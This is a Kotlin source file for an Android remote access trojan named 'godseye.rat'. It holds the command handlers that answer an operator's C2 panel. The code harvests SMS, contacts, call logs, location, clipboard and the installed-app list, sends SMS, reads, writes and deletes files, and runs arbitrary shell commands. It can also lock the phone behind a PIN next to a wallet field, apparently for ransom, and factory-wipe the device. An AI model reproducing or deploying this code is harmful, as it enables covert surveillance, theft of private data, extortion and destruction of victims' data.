package com.godseye.rat

import android.content.Context
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.Settings
import android.util.Base64
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.BufferedReader
import java.io.InputStreamReader

/**
 * Command implementations. All return JSON strings for the WS reply.
 * Base64 is android.util.Base64 (API 1+) — never java.util.Base64 (API 26+).
 * Command names match the C2 panel exactly.
 */
object Cmd {

    private fun ok(type: String, id: String, extra: JSONObject.() -> Unit = {}): String =
        JSONObject().put("type", type).put("id", id).apply(extra).toString()

    private fun err(id: String, msg: String): String =
        JSONObject().put("type", "error").put("id", id).put("error", msg).toString()

    // ── sms ────────────────────────────────────────────────────────────────

    fun smsJson(ctx: Context, id: String): String {
        val arr = JSONArray()
        try {
            val cur = ctx.contentResolver.query(
                Uri.parse("content://sms"), null, null, null, "date DESC LIMIT 200")
            cur?.use {
                while (it.moveToNext()) {
                    arr.put(JSONObject()
                        .put("from",  it.getString(it.getColumnIndexOrThrow("address")))
                        .put("body",  it.getString(it.getColumnIndexOrThrow("body")))
                        .put("ts",    it.getLong(it.getColumnIndexOrThrow("date")) / 1000)
                        .put("type",  it.getInt(it.getColumnIndexOrThrow("type"))))
                }
            }
        } catch (_: Throwable) {}
        return ok("sms", id, { put("data", arr) })
    }

    fun smsSend(ctx: Context, id: String, to: String, body: String): String {
        return try {
            val sms = android.telephony.SmsManager.getDefault()
            sms.sendTextMessage(to, null, body, null, null)
            ok("ack", id)
        } catch (t: Throwable) {
            err(id, t.message ?: "sms_send_failed")
        }
    }

    // ── contacts ─────────────────────────────────────────────────────────

    fun contactsJson(ctx: Context, id: String): String {
        val arr = JSONArray()
        try {
            val cur = ctx.contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)
            cur?.use {
                while (it.moveToNext()) {
                    arr.put(JSONObject()
                        .put("name", it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)))
                        .put("num",  it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER))))
                }
            }
        } catch (_: Throwable) {}
        return ok("contacts", id, { put("data", arr) })
    }

    // ── calls ────────────────────────────────────────────────────────────

    fun callsJson(ctx: Context, id: String): String {
        val arr = JSONArray()
        try {
            val cur = ctx.contentResolver.query(
                CallLog.Calls.CONTENT_URI, null, null, null, "date DESC LIMIT 100")
            cur?.use {
                while (it.moveToNext()) {
                    arr.put(JSONObject()
                        .put("num",  it.getString(it.getColumnIndexOrThrow(CallLog.Calls.NUMBER)))
                        .put("type", it.getInt(it.getColumnIndexOrThrow(CallLog.Calls.TYPE)))
                        .put("ts",   it.getLong(it.getColumnIndexOrThrow(CallLog.Calls.DATE)) / 1000))
                }
            }
        } catch (_: Throwable) {}
        return ok("calls", id, { put("data", arr) })
    }

    // ── location ─────────────────────────────────────────────────────────

    fun locJson(ctx: Context, id: String): String {
        return try {
            val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as android.location.LocationManager
            val p  = lm.getProviders(true).firstOrNull()
            val loc = p?.let { lm.getLastKnownLocation(it) }
            if (loc != null)
                ok("loc", id, {
                    put("lat", loc.latitude); put("lon", loc.longitude)
                    put("acc", loc.accuracy.toDouble())
                })
            else
                ok("loc", id, { put("lat", 0); put("lon", 0); put("acc", 0) })
        } catch (_: Throwable) {
            ok("loc", id, { put("lat", 0); put("lon", 0); put("acc", 0) })
        }
    }

    // ── clipboard ────────────────────────────────────────────────────────

    fun clipboard(ctx: Context, id: String): String {
        return try {
            val cm = ctx.getSystemService(Context.CLIPBOARD_SERVICE) as android.content.ClipboardManager
            val txt = cm.primaryClip?.getItemAt(0)?.coerceToText(ctx)?.toString() ?: ""
            ok("clip", id, { put("data", txt) })
        } catch (_: Throwable) {
            ok("clip", id, { put("data", "") })
        }
    }

    // ── files ────────────────────────────────────────────────────────────

    fun filesJson(id: String, path: String): String {
        val arr = JSONArray()
        try {
            File(path).listFiles()?.forEach { f ->
                arr.put(JSONObject()
                    .put("name", f.name)
                    .put("dir",  f.isDirectory)
                    .put("size", f.length()))
            }
        } catch (_: Throwable) {}
        return ok("files", id, { put("path", path); put("data", arr) })
    }

    fun readFile(id: String, path: String): String {
        return try {
            val b = File(path).readBytes()
            ok("read", id, {
                put("path", path)
                put("b64", Base64.encodeToString(b, Base64.NO_WRAP))
            })
        } catch (t: Throwable) {
            err(id, t.message ?: "read_failed")
        }
    }

    fun writeFile(id: String, path: String, b64: String): String {
        return try {
            val data = Base64.decode(b64, Base64.DEFAULT)
            val f = File(path)
            f.parentFile?.mkdirs()
            f.writeBytes(data)
            ok("ack", id)
        } catch (t: Throwable) {
            err(id, t.message ?: "write_failed")
        }
    }

    fun deleteFile(id: String, path: String): String {
        return try {
            File(path).delete()
            ok("ack", id)
        } catch (t: Throwable) {
            err(id, t.message ?: "delete_failed")
        }
    }

    // ── shell ────────────────────────────────────────────────────────────

    fun shellExec(id: String, cmdStr: String, timeoutMs: Long): String {
        val out = StringBuilder()
        var proc: Process? = null
        try {
            proc = Runtime.getRuntime().exec(arrayOf("sh", "-c", cmdStr))
            val stdout = BufferedReader(InputStreamReader(proc.inputStream))
            val stderr = BufferedReader(InputStreamReader(proc.errorStream))
            val so = Thread { stdout.lines().forEach { out.append(it).append('\n') } }
            val se = Thread { stderr.lines().forEach { out.append(it).append('\n') } }
            so.start(); se.start()
            proc.waitFor(timeoutMs / 1000, java.util.concurrent.TimeUnit.SECONDS)
            so.join(2000); se.join(2000)
        } catch (t: Throwable) {
            out.append("error: ${t.message}")
        } finally {
            proc?.destroy()
        }
        return ok("shell", id, { put("stdout", out.toString()) })
    }

    // ── apps ─────────────────────────────────────────────────────────────

    fun appsJson(ctx: Context, id: String): String {
        val arr = JSONArray()
        try {
            val pm = ctx.packageManager
            pm.getInstalledApplications(0).forEach { app ->
                arr.put(JSONObject()
                    .put("pkg",   app.packageName)
                    .put("label", pm.getApplicationLabel(app).toString())
                    .put("sys",   (app.flags and android.content.pm.ApplicationInfo.FLAG_SYSTEM) != 0)
                    .put("ver",   pm.getPackageInfo(app.packageName, 0).versionName ?: ""))
            }
        } catch (_: Throwable) {}
        return ok("apps", id, { put("data", arr) })
    }

    // ── device info ──────────────────────────────────────────────────────

    fun deviceJson(ctx: Context, id: String): String {
        return ok("device", id, {
            put("model",   Build.MODEL)
            put("brand",   Build.BRAND)
            put("android", Build.VERSION.RELEASE)
            put("sdk",     Build.VERSION.SDK_INT)
            put("product", Build.PRODUCT)
        })
    }

    // ── clone (full info snapshot for panel info tab) ───────────────────

    fun clone(ctx: Context, id: String): String {
        val dev = JSONObject()
            .put("model",   Build.MODEL)
            .put("brand",   Build.BRAND)
            .put("android", Build.VERSION.RELEASE)
            .put("sdk",     Build.VERSION.SDK_INT)
            .put("product", Build.PRODUCT)
        val loc = try {
            val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as android.location.LocationManager
            val p  = lm.getProviders(true).firstOrNull()
            val l  = p?.let { lm.getLastKnownLocation(it) }
            if (l != null) JSONObject().put("lat", l.latitude).put("lon", l.longitude)
            else JSONObject().put("lat", 0).put("lon", 0)
        } catch (_: Throwable) { JSONObject().put("lat", 0).put("lon", 0) }
        val clip = try {
            val cm = ctx.getSystemService(Context.CLIPBOARD_SERVICE) as android.content.ClipboardManager
            cm.primaryClip?.getItemAt(0)?.coerceToText(ctx)?.toString() ?: ""
        } catch (_: Throwable) { "" }
        return ok("clone", id, {
            put("device", dev); put("loc", loc); put("clip", clip)
        })
    }

    // ── lock / unlock ────────────────────────────────────────────────────

    fun lock(ctx: Context, id: String, pin: String, wallet: String,
             contact: String, maxTries: Int): String {
        Config.lockPin  = pin
        Config.wallet   = wallet
        Config.contact  = contact
        Config.maxTries = maxTries
        val i = Intent(ctx, LockActivity::class.java).apply {
            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
        }
        ctx.startActivity(i)
        return ok("ack", id)
    }

    fun unlock(ctx: Context, id: String): String {
        Config.lockPin = ""
        LockActivity.active   = false
        LockActivity.tryCount = 0
        ctx.sendBroadcast(Intent("com.godseye.rat.FORCE_UNLOCK"))
        return ok("ack", id)
    }

    // ── factory reset ────────────────────────────────────────────────────

    fun factoryReset(ctx: Context, id: String): String {
        return try {
            val dpm = ctx.getSystemService(Context.DEVICE_POLICY_SERVICE) as android.app.admin.DevicePolicyManager
            val cn  = android.content.ComponentName(ctx, RatAdminReceiver::class.java)
            if (dpm.isAdminActive(cn)) {
                dpm.wipeData(0)
                ok("ack", id)
            } else {
                err(id, "device_admin_not_active")
            }
        } catch (t: Throwable) {
            err(id, t.message ?: "wipe_failed")
        }
    }
}